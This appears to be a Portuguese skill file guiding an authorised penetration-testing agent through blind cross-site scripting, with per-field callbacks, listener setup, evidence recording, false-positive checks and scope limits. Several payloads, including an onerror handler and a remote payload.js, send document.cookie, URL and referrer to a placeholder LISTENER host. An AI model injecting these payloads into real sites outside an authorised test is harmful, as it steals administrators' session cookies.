---
title: XSS — Blind XSS e confirmação out-of-band
tags: [xss, blind, oob, callback, interactsh, stored, painel, header]
upstream: xss-skills-material/Blind XSS.md
---

# XSS — blind XSS e confirmação out-of-band

> Blind XSS não aparece para você: executa no navegador de um admin/atendente.
> A prova é o **callback** no seu listener. Sem callback, não há confirmação.

## Quando usar

- Entradas que você não vê renderizadas: formulário de contato/suporte, cadastro,
  perfil, ticket, avaliação pendente, nome de projeto.
- Headers que aparecem em painéis: `User-Agent`, `Referer`, `X-Forwarded-For`.
- Qualquer campo cujo destino é "outro usuário" ou "painel administrativo".

## 1. Identificador único por campo

Se você injeta o mesmo payload em 10 campos, não sabe qual disparou. Coloque o
campo no **caminho** do callback:

| Campo | Payload |
|---|---|
| Nome | `<script src="https://LISTENER/nome"></script>` |
| Site | `"><script src="https://LISTENER/site"></script>` |
| Bio | `<script src="https://LISTENER/bio"></script>` |
| User-Agent | `<script src="https://LISTENER/ua"></script>` |

Quando o listener receber `GET /bio`, você sabe exatamente qual campo executou.

## 2. Listener (out-of-band)

Opções: Burp Collaborator, interactsh, ou servidor próprio.

```bash
# interactsh (se instalado)
interactsh-client -v

# servidor próprio simples (registra método, caminho e query)
python3 -m http.server 8000 --bind 0.0.0.0
```

**Limite do agente**: `http_request`/`shell` bloqueiam hosts fora do escopo.
Para usar o listener dentro da execução, autorize-o explicitamente
(`--allow-host listener.exemplo`). Caso contrário, a etapa OOB é manual: o
operador injeta e observa o listener, e o agente documenta a limitação.

## 3. Payloads (quando `<script>` é filtrado)

```html
<script src="https://LISTENER/campo"></script>
<img src=x onerror="this.src='https://LISTENER/campo?c='+encodeURIComponent(document.cookie)">
<svg onload="fetch('https://LISTENER/campo')">
<link rel="prefetch" href="https://LISTENER/campo">
```

Script remoto (mais fácil de manter e de registrar contexto):

```javascript
// payload.js no seu servidor
new Image().src = "https://LISTENER/log?c=" + btoa(document.cookie)
                + "&u=" + btoa(document.URL)
                + "&o=" + btoa(document.referrer);
```

```html
<script src="https://LISTENER/payload.js"></script>
```

`btoa` evita que caracteres especiais quebrem a URL do callback.

## 4. Adivinhar como fechar a tag

Em automação, o contexto é desconhecido. Um fechamento que cobre vários casos:

```
';"/></textarea></script>
```

Polyglot mais completo (quando o filtro permite):

```html
javascript:/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><svg onload=fetch(`https://LISTENER/x`)>
```

## 5. Medir a janela de exposição

Anote o tempo entre a injeção e o callback. Isso mostra ao cliente com que
frequência os admins revisam os dados — informação valiosa no relatório e para
priorizar a correção.

## Evidência mínima (`record_finding`)

- `evidence`: a requisição de injeção (campo + payload) **e** a linha de log do
  listener com data/hora, caminho e, se houver, cookie/origem.
- `control_evidence`: injeção de um valor inócuo no mesmo campo, sem callback
  (prova que o callback veio do payload).
- `impact`: o contexto do callback (cookie de admin, origem do painel).
- Redija segredos reais: registre amostra mínima, nunca o dump completo.

## Cobertura (`record_coverage`)

- `blind-formularios` — quais formulários/campos testados?
- `blind-headers` — quais headers testados?
- `callback-recebido` — qual campo disparou e quando?
- `sem-callback` — campos testados sem retorno (resultado `inconclusive`).

## Falsos positivos e kill signals

- Sem callback: **não é achado**. Pode ser campo não renderizado, sanitizado ou
  apenas ainda não revisado. Registre como inconclusivo.
- Callback de DNS apenas (sem HTTP) pode ser prefetch/preview do provedor, não
  execução: exija requisição HTTP ao caminho único.
- Callback de um scanner/seu próprio tráfego: confira o caminho único.
- Payload quebrou o layout mas não executou: HTML injection, não XSS.

## Orçamento e parada

- Blind XSS depende do tempo do alvo: injete, registre e siga com outros testes;
  volte ao listener no fim.
- Não repita a injeção em massa: um payload por campo, caminho único.
- Encerre o vetor quando tiver callback ou quando a matriz de campos estiver
  coberta.
